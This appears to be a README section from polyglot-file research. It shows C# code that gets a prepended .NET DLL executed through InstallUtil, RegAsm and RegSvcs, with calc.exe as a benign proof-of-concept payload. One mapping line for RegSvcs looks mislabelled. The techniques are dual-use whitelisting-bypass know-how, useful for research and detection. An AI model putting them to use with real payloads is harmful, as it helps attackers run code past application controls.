# PolygLOtL / DLL (.NET)
- prepending of Dynamic Link Library (DLL) written with .NET (e.g. C# or Visual Basic)
- source code project [[here](./vs2022/dotnet_dll/)]
- `InstallUtil.exe <dll>` &rarr; `InstallUtil.cs/Install`
- `InstallUtil.exe /U <dll>` &rarr; `InstallUtil.cs/Uninstall`
- `RegAsm.exe /U <dll>` &rarr; `RegAsm.cs/UnregisterClass`
- `RegSvcs.exe <dll>` &rarr; `RegAsm.cs/UnregisterClass`
- implementation for `InstallUtil`
    ```cs
    using System.ComponentModel;
    using System.Configuration.Install;
    using System.Diagnostics;

    [RunInstaller(true)]
    public class InstallUtil : Installer
    {
        public override void Install(System.Collections.IDictionary stateSaver)
        {
            Process.Start("calc.exe");
        }

        public override void Uninstall(System.Collections.IDictionary savedState)
        {
            Process.Start("calc.exe");
        }
    }
    ```
- implementation for `RegAsm` (requires custom signature (".net strong name"))
    ```cs
    using System;
    using System.Diagnostics;
    using System.Runtime.InteropServices;

    [ComVisible(true)]
    [Guid("AB12CD34-5678-90EF-ABCD-1234567890AB")]
    [ClassInterface(ClassInterfaceType.None)]
    public class RegAsm
    {
        [ComUnregisterFunction]
        public static void UnregisterClass(string key)
        {
            Process.Start("calc.exe");
        }
    }
    ```
- implementation for `RegSvcs` (requires custom signature (".net strong name"))
    ```cs
    using System;
    using System.Diagnostics;
    using System.EnterpriseServices;
    using System.Runtime.InteropServices;

    [ComVisible(true)]
    [Guid("12345678-ABCD-1234-DCBA-87654321ABCD")]
    [ClassInterface(ClassInterfaceType.None)]
    public class RegSvcs : ServicedComponent
    {
        public RegSvcs()
        {
            Process.Start("calc.exe");
        }
    }
    ```
